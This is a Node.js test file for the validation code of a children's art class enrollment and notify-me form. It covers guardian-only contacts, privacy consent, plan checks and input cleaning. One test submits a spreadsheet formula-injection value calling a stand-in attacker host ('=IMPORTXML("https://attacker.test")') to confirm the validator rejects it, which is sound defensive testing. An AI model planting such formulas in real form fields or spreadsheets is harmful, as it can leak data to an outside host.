'use strict';

const test = require('node:test');
const assert = require('node:assert/strict');
const crypto = require('node:crypto');
const {
  VALID_INTERESTS,
  clean,
  validateEnrollment,
  validateNotify
} = require('../lib/validation');

const config = {
  privacyVersion: '2027-01',
  retentionDays: 120
};

function enrollment(overrides = {}) {
  return {
    requestId: crypto.randomUUID(),
    studentName: 'Sample Student',
    grade: 'Grade 5',
    mode: 'Online',
    guardianName: 'Sample Guardian',
    guardianPhone: '0917 123 4567',
    guardianEmail: 'Guardian@Example.test',
    notes: 'Beginner',
    discounts: {
      earlyBird: false,
      trial: false,
      sibling: false,
      friend: false
    },
    plan: 'full',
    quotedTotal: 4000,
    guardianAttestation: true,
    privacyConsent: true,
    privacyVersion: '2027-01',
    ...overrides
  };
}

function notify(overrides = {}) {
  return {
    requestId: crypto.randomUUID(),
    guardianName: 'Sample Guardian',
    guardianPhone: '+63 917 123 4567',
    guardianEmail: 'guardian@example.test',
    interest: 'Term 2: Digital Illustration',
    privacyConsent: true,
    privacyVersion: '2027-01',
    ...overrides
  };
}

test('valid enrollment normalizes guardian-only correspondence and records attestation', () => {
  const checked = validateEnrollment(enrollment({ studentEmail: 'must-not-pass@example.test' }), config);
  assert.equal(checked.ok, true);
  assert.equal(checked.data.guardianEmail, 'guardian@example.test');
  assert.equal(checked.data.guardianAttestation, true);
  assert.equal(checked.data.term, 'Term 1: Graphic Design');
  assert.equal(checked.data.planInstallments, 1);
  assert.equal(checked.data.retentionDays, 120);
  assert.equal(checked.data.source, 'creative-digital-arts-vercel');
  assert.match(checked.data.payloadHash, /^[a-f0-9]{64}$/);
  assert.equal(Object.hasOwn(checked.data, 'studentEmail'), false);
});

test('payload fingerprint is stable across retries but changes with submitted details', async () => {
  const body = enrollment();
  const first = validateEnrollment(body, config).data.payloadHash;
  await new Promise((resolve) => setTimeout(resolve, 2));
  const retry = validateEnrollment(body, config).data.payloadHash;
  const changed = validateEnrollment({ ...body, notes: 'Changed after timeout' }, config).data.payloadHash;
  assert.equal(retry, first);
  assert.notEqual(changed, first);
});

test('guardian attestation and current privacy consent are mandatory', () => {
  const checked = validateEnrollment(enrollment({
    guardianAttestation: false,
    privacyConsent: false,
    privacyVersion: 'old-version'
  }), config);
  assert.equal(checked.ok, false);
  assert.match(checked.errors.guardianAttestation, /parent|guardian/i);
  assert.match(checked.errors.privacyConsent, /privacy/i);
});

test('student email is not part of enrollment validation or output', () => {
  const body = enrollment({ studentEmail: 'not-an-email' });
  const checked = validateEnrollment(body, config);
  assert.equal(checked.ok, true);
  assert.equal(Object.hasOwn(checked.data, 'studentEmail'), false);
});

test('invalid plan, quote, sibling identity and contact details are rejected', () => {
  const checked = validateEnrollment(enrollment({
    guardianPhone: '123',
    guardianEmail: 'invalid',
    plan: 'invented',
    quotedTotal: -1,
    discounts: { sibling: true },
    siblingName: '',
    siblingGrade: 'Grade 2'
  }), config);
  assert.equal(checked.ok, false);
  for (const field of ['guardianPhone', 'guardianEmail', 'plan', 'quotedTotal', 'siblingName', 'siblingGrade']) {
    assert.ok(checked.errors[field], `expected error for ${field}`);
  }
});

test('notify-me accepts only guardian contact and a listed program/term interest', () => {
  const checked = validateNotify(notify({ childName: 'Must Not Be Copied' }), config);
  assert.equal(checked.ok, true);
  assert.deepEqual(
    Object.keys(checked.data).sort(),
    [
      'consentVersion',
      'consentedAt',
      'guardianEmail',
      'guardianName',
      'guardianPhone',
      'interest',
      'payloadHash',
      'requestId',
      'retentionDays',
      'source'
    ].sort()
  );
  assert.equal(Object.hasOwn(checked.data, 'childName'), false);
  assert.ok(VALID_INTERESTS.includes(checked.data.interest));
});

test('notify-me rejects arbitrary interest and stale privacy version', () => {
  const checked = validateNotify(notify({
    interest: '=IMPORTXML("https://attacker.test")',
    privacyVersion: 'old'
  }), config);
  assert.equal(checked.ok, false);
  assert.ok(checked.errors.interest);
  assert.ok(checked.errors.privacyConsent);
});

test('clean removes control characters, collapses whitespace, trims and caps length', () => {
  assert.equal(clean('  A\u0000   B\n C  ', 5), 'A B C');
});
